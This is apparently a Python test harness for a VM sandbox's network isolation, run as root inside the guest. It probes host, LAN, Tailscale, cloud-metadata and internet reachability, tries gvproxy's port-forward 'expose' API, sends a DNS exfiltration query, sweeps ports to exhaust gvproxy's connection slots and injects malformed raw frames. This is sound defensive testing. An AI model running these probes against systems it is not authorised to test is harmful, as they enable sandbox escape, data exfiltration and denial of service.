#!/usr/bin/env python3
"""Runs as root inside the computer and tries to reach what nothing inside should reach.

usage: guest-attack.py CONFIG.json [cases|starve|frames|probe|metadata-ping]
  cases   every case below, one line each: "<case> <result> <detail>"
  starve  sweeps that fill gvproxy's 128 in-flight TCP slots, then an allowed connection
  frames  #435 finding 1: frames shorter than an Ethernet header and a lone "VFKT", sent raw
  probe   a short reachability probe (internet TCP, UDP, ping, a name, the gateway), for the
          fail-closed and restart tests

Results: reached (a connection or an answer came back), refused (reset at once), timeout,
noreply (UDP or ping got nothing), unreach (the kernel had no route), or the HTTP status.
"""
import concurrent.futures as cf
import json
import os
import random
import socket
import struct
import subprocess
import sys
import time

C = json.load(open(sys.argv[1]))
WHAT = sys.argv[2] if len(sys.argv) > 2 else "cases"
GW, NAT = C["gw"], C["hostnat"]


def say(case, result, detail=""):
    print(f"{case} {result} {detail}".rstrip(), flush=True)


def tcp(host, port, timeout=3.0, banner=False):
    t0 = time.monotonic()
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.settimeout(timeout)
    try:
        s.connect((host, port))
        got = ""
        if banner:
            try:
                s.settimeout(1.5)
                got = s.recv(64).decode(errors="replace").strip().replace(" ", "_")[:40]
            except OSError:
                pass
        return "reached", f"{(time.monotonic() - t0) * 1000:.0f}ms {got}".strip()
    except ConnectionRefusedError:
        return "refused", f"{(time.monotonic() - t0) * 1000:.0f}ms"
    except socket.timeout:
        return "timeout", f"{timeout:.1f}s"
    except OSError as e:
        return "unreach", f"{e.strerror}"
    finally:
        s.close()


def tcpdata(host, port, timeout=3.0):
    """Connect, send an HTTP request, and count it reached only when bytes come back: with the
    hand-off, gvproxy completes the computer's handshake before anything is dialled."""
    t0 = time.monotonic()
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.settimeout(timeout)
    try:
        s.connect((host, port))
    except ConnectionRefusedError:
        s.close()
        return "refused", f"{(time.monotonic() - t0) * 1000:.0f}ms"
    except socket.timeout:
        s.close()
        return "timeout", f"{timeout:.1f}s"
    except OSError as e:
        s.close()
        return "unreach", e.strerror
    try:
        s.sendall(f"GET / HTTP/1.0\r\nHost: {host}\r\n\r\n".encode())
        got = s.recv(64)
        if got:
            return "reached", f"{(time.monotonic() - t0) * 1000:.0f}ms " + got[:20].decode(errors="replace").replace(" ", "_").replace("\r\n", "|")
        return "connected-then-closed", f"{(time.monotonic() - t0) * 1000:.0f}ms"
    except ConnectionResetError:
        return "connected-then-reset", f"{(time.monotonic() - t0) * 1000:.0f}ms"
    except socket.timeout:
        return "connected-no-data", f"{timeout:.1f}s"
    except OSError as e:
        return "connected-then-" + (e.strerror or "error").replace(" ", "-"), ""
    finally:
        s.close()


def udp(host, port, payload=b"hello-from-inside", timeout=2.0):
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    s.settimeout(timeout)
    try:
        s.sendto(payload, (host, port))
        data, _ = s.recvfrom(2048)
        return "reached", data[:40].decode(errors="replace").strip().replace(" ", "_")
    except socket.timeout:
        return "noreply", ""
    except OSError as e:
        return "unreach", e.strerror
    finally:
        s.close()


def dnsq(server, name, port=53, timeout=2.0, qtype=1):
    q = struct.pack(">HHHHHH", random.randint(0, 65535), 0x0100, 1, 0, 0, 0)
    for label in name.split("."):
        q += bytes([len(label)]) + label.encode()
    q += b"\0" + struct.pack(">HH", qtype, 1)
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    s.settimeout(timeout)
    t0 = time.monotonic()
    try:
        s.sendto(q, (server, port))
        r, _ = s.recvfrom(4096)
    except socket.timeout:
        return "noreply", ""
    except OSError as e:
        return "unreach", e.strerror
    finally:
        s.close()
    rcode = r[3] & 0x0F
    an = struct.unpack(">H", r[6:8])[0]
    ips, i = [], 12
    while r[i] != 0:
        i += r[i] + 1
    i += 5
    for _ in range(an):
        if r[i] & 0xC0 == 0xC0:
            i += 2
        else:
            while r[i] != 0:
                i += r[i] + 1
            i += 1
        t, _, _, ln = struct.unpack(">HHIH", r[i:i + 10])
        i += 10
        if t == 1 and ln == 4:
            ips.append(socket.inet_ntoa(r[i:i + 4]))
        i += ln
    ms = f"{(time.monotonic() - t0) * 1000:.0f}ms"
    names = {0: "NOERROR", 2: "SERVFAIL", 3: "NXDOMAIN", 5: "REFUSED"}
    if rcode == 0 and ips:
        return "reached", ",".join(ips[:2]) + " " + ms
    return ("answered-" + names.get(rcode, str(rcode))), ms


def ping(host, count=3):
    p = subprocess.run(["ping", "-n", "-c", str(count), "-i", "0.2", "-W", "1", host],
                       capture_output=True, text=True)
    got = [l for l in p.stdout.splitlines() if "bytes from" in l]
    if got:
        return "reached", f"{len(got)}/{count} " + got[0].split("time=")[-1].replace(" ", "")
    err = (p.stderr.strip().splitlines() or [""])[0].replace(" ", "_")[:50]
    return "noreply", err


def http(method, host, path, body=None, timeout=3.0):
    t0 = time.monotonic()
    s = socket.socket()
    s.settimeout(timeout)
    try:
        s.connect((host, 80))
        b = json.dumps(body).encode() if body is not None else b""
        s.sendall(f"{method} {path} HTTP/1.1\r\nHost: {host}\r\nContent-Type: application/json\r\n"
                  f"Content-Length: {len(b)}\r\nConnection: close\r\n\r\n".encode() + b)
        r = b""
        while True:
            c = s.recv(4096)
            if not c:
                break
            r += c
        line = r.split(b"\r\n", 1)[0].decode(errors="replace")
        bodytxt = r.split(b"\r\n\r\n", 1)[-1][:80].decode(errors="replace").replace(" ", "_").replace("\n", "")
        code = line.split(" ")[1] if " " in line else "?"
        return ("reached" if code.startswith("2") else "http" + code), bodytxt
    except ConnectionRefusedError:
        return "refused", f"{(time.monotonic() - t0) * 1000:.0f}ms"
    except socket.timeout:
        return "timeout", ""
    except OSError as e:
        return "unreach", e.strerror
    finally:
        s.close()


def sweep(host, ports, timeout=0.5):
    def one(p):
        return p, tcp(host, p, timeout)[0]
    with cf.ThreadPoolExecutor(128) as ex:
        res = list(ex.map(one, ports))
    opened = [str(p) for p, r in res if r == "reached"]
    refused = sum(1 for _, r in res if r == "refused")
    pending = sum(1 for _, r in res if r == "timeout")
    return ("open:" + (",".join(opened) or "none")), f"refused={refused} timeout={pending} of {len(ports)}"


def cases():
    nonce = C["nonce"]
    say("api-list", *http("GET", GW, "/services/forwarder/all"))
    say("api-expose", *http("POST", GW, "/services/forwarder/expose",
                            {"local": f"0.0.0.0:{C['expose_port']}", "remote": "192.168.127.2:22", "protocol": "tcp"}))
    say("hostnat-ports", *sweep(NAT, [22, 80, 443, 3773, 5000, 5432, 7000, 7265, C["tcp_lo"], C["tcp_any"]]))
    say("hostnat-tcp-loopback-only", *tcp(NAT, C["tcp_lo"], banner=True))
    say("hostnat-tcp-all-addresses", *tcp(NAT, C["tcp_any"], banner=True))
    say("hostnat-udp-loopback-only", *udp(NAT, C["udp_lo"]))
    say("hostnat-ping", *ping(NAT))
    for name, a in C["mac_addrs"].items():
        say(f"mac-{name}-tcp-sentinel", *tcp(a, C["tcp_any"], banner=True))
        say(f"mac-{name}-tcp-airplay7000", *tcp(a, 7000))
        say(f"mac-{name}-udp-sentinel", *udp(a, C["udp_any"]))
        say(f"mac-{name}-ping", *ping(a))
    say("router-ping", *ping(C["router"]))
    say("router-tcp80", *tcp(C["router"], 80))
    say("router-dns-udp", *dnsq(C["router"], "example.com"))
    say("lan-linux-ping", *ping(C["linux"]))
    say("lan-linux-ssh", *tcp(C["linux"], 22, banner=True))
    say("tailscale-dns-udp", *dnsq("100.100.100.100", "example.com"))
    say("tailscale-ping", *ping("100.100.100.100"))
    say("metadata-tcp", *tcp("169.254.169.254", 80))
    say("metadata-udp", *udp("169.254.169.254", 53))
    say("zero-net-tcp", *tcp("0.0.0.1", 80, 2.0))
    say("internet-tcp", *tcpdata("1.1.1.1", 80))
    say("internet-udp-dns", *dnsq("1.1.1.1", "example.com"))
    say("internet-ping", *ping("1.1.1.1"))
    say("dns-name", *dnsq(GW, "example.com"))
    say("dns-exfil", *dnsq(GW, f"x{nonce}.exfil.example"))
    say("dns-tcp-gateway", *tcp(GW, 53))
    say("gateway-7790-udp", *udp(GW, 7790))


def starve():
    """Last, because each port gvproxy dials out for holds one of its 128 in-flight slots for up
    to 30 s, and every new TCP connection waits behind them."""
    say("gateway-7790-tcp", *tcp(GW, 7790, 3.0))
    say("gateway-ports", *sweep(GW, list(range(1, 1025)) + [2222, 3128, 5432, 7000, 7790, 8080, 11434]))
    say("after-gateway-sweep-internet-tcp", *tcpdata("1.1.1.1", 80, 10.0))
    time.sleep(31)
    say("blackhole-syns", *sweep("8.8.8.8", list(range(1000, 1200)), 0.3))
    say("after-blackhole-internet-tcp", *tcpdata("1.1.1.1", 80, 10.0))


def metadata_ping():
    say("metadata-ping", *ping("169.254.169.254", 3))


def probe():
    say("probe-internet-tcp", *tcpdata("1.1.1.1", 80, 2.0))
    say("probe-internet-udp-dns", *dnsq("1.1.1.1", "example.com", timeout=1.5))
    say("probe-internet-ping", *ping("1.1.1.1", 2))
    say("probe-dns-name", *dnsq(GW, "example.com", timeout=1.5))
    say("probe-hostnat-tcp", *tcp(NAT, C["tcp_any"], 2.0))
    say("probe-gateway-dns-tcp", *tcp(GW, 53, 2.0))


def frames():
    """Short frames and a lone VFKT through the card, then whether the link still works."""
    dev = C.get("dev", "eth0")
    s = socket.socket(socket.AF_PACKET, socket.SOCK_RAW)
    s.bind((dev, 0))
    sent = []
    for body in [b"\x01", b"\x01\x02", b"VFKT", b"\x00" * 6, b"\xff" * 13, b"\xff" * 14]:
        try:
            s.send(body)
            sent.append(str(len(body)))
        except OSError as e:
            sent.append(f"{len(body)}:{e.errno}")
    s.close()
    say("frames-sent", "ok", "lengths=" + ",".join(sent))
    time.sleep(1.0)
    say("after-frames-dns-name", *dnsq(GW, "example.com", timeout=2.0))
    say("after-frames-gateway-dns-tcp", *tcp(GW, 53, 2.0))
    say("after-frames-internet-tcp", *tcpdata("1.1.1.1", 80, 3.0))


{"cases": cases, "starve": starve, "frames": frames, "probe": probe, "metadata-ping": metadata_ping}[WHAT]()
